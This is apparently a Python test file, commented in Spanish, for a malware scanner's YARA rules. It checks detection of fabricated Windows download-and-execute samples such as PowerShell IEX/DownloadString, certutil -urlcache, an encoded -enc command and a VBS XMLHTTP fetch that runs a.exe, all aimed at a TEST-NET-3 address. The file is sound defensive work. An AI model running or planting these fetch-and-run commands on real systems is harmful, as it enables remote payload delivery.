# Se lanza con: python tests/test_yara.py (necesita las reglas descargadas con «remany actualiza» y usa notepad.exe del propio Windows)
from pathlib import Path

import yara_x

from remany import estatico

# Sin reglas descargadas: no es un error, da None
reglas_reales = estatico.REGLAS
estatico.REGLAS = Path("carpeta-que-no-existe")
assert estatico.yara(b"cualquier cosa") is None
estatico.REGLAS = reglas_reales
estatico.cargar_reglas.cache_clear()  # cargar_reglas recuerda su resultado (None, en este caso)

# Una regla escrita aquí, con bytes inofensivos: coincide con unos bytes y no con otros
de_prueba = yara_x.compile('rule prueba_remany { meta: description = "regla de prueba" strings: $a = "remany-inofensivo" condition: $a }')
cargar_reglas = estatico.cargar_reglas
estatico.cargar_reglas = lambda: de_prueba
assert estatico.yara(b"hola remany-inofensivo adios") == [("prueba_remany", "regla de prueba")]
assert estatico.yara(b"hola remany adios") == []

# 2026-11-23: las reglas propias de remAny (remany/scripts.yar) van con el paquete y cuentan también sin las de YARA Forge. Muestras inofensivas fabricadas: solo texto,
# y la dirección es de TEST-NET-3 (no existe). Antes, un .js descargador de manual salía «sin indicios»
URL = "http://203.0.113.9/a"
muestras = [
    ("remany_descarga_y_ejecuta_powershell", f'var s = new ActiveXObject("WScript.Shell"); s.Run("powershell -c IEX (New-Object Net.WebClient).DownloadString(\'{URL}\')");'),
    ("remany_descarga_y_ejecuta_powershell", f"powershell -w hidden -c iex(iwr -useb {URL})"),
    ("remany_descarga_y_ejecuta_powershell", f"powershell -c \"iwr {URL} -UseBasicParsing | iex\""),
    ("remany_descarga_y_ejecuta_powershell", f"(New-Object Net.WebClient).DownloadFile('{URL}.exe', \"$env:TEMP\\a.exe\"); Start-Process \"$env:TEMP\\a.exe\""),
    ("remany_script_descarga_y_ejecuta", f'Set h = CreateObject("MSXML2.XMLHTTP")\r\nh.Open "GET", "{URL}", False\r\nCreateObject("WScript.Shell").Run "a.exe"'),
    ("remany_powershell_codificado", "powershell.exe -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBi"),
    ("remany_herramienta_windows_descarga", f"certutil -urlcache -split -f {URL}.exe a.exe"),
    ("remany_carga_en_memoria", "[System.Reflection.Assembly]::Load([Convert]::FromBase64String($b))"),
]
estatico.cargar_reglas = lambda: None  # sin las de YARA Forge
for regla, texto in muestras:
    for codificado in (texto.encode(), texto.encode("utf-16-le")):  # también en UTF-16, como la orden de un acceso directo .lnk
        nombres = [n for n, _ in estatico.yara(b"L\0\0\0" + codificado if codificado[1:2] == b"\0" else codificado) or []]
        assert regla in nombres, (regla, texto, nombres)
assert all(descripcion for _, descripcion in estatico.yara(muestras[-1][1].encode())), "cada regla dice qué ha visto"
# Lo que no basta: descargar sin ejecutar, ejecutar sin descargar, la palabra suelta, una lista de palabras clave (como la de un resaltador de sintaxis en un .js
# empaquetado: daba una falsa alarma en VS Code), la llamada a un objeto sin descarga... y nada en un ejecutable de Windows (un programa legítimo puede llevarlo en su código)
for inocente in (b"Invoke-WebRequest https://example.com/x.zip -OutFile x.zip", b"Start-Process notepad.exe", b"powershell -NoProfile -File arreglo.ps1",
                 b'Set s = CreateObject("WScript.Shell")', b"echo certutil", b'["iex","invoke-webrequest","start-process","createobject","xmlhttp","wscript.shell"]',
                 b'FunctionsToExport = @("Invoke-Expression", "Invoke-WebRequest", "Invoke-RestMethod")', b"MZ" + muestras[0][1].encode()):
    assert estatico.yara(inocente) is None, inocente
estatico.cargar_reglas = cargar_reglas

# Las reglas de verdad (las que baja «remany actualiza») compilan y notepad.exe no da coincidencias
assert estatico.cargar_reglas() is not None, "faltan las reglas: ejecuta «remany actualiza»"
assert estatico.yara(Path(r"C:\Windows\System32\notepad.exe").read_bytes()) == []

print("OK")
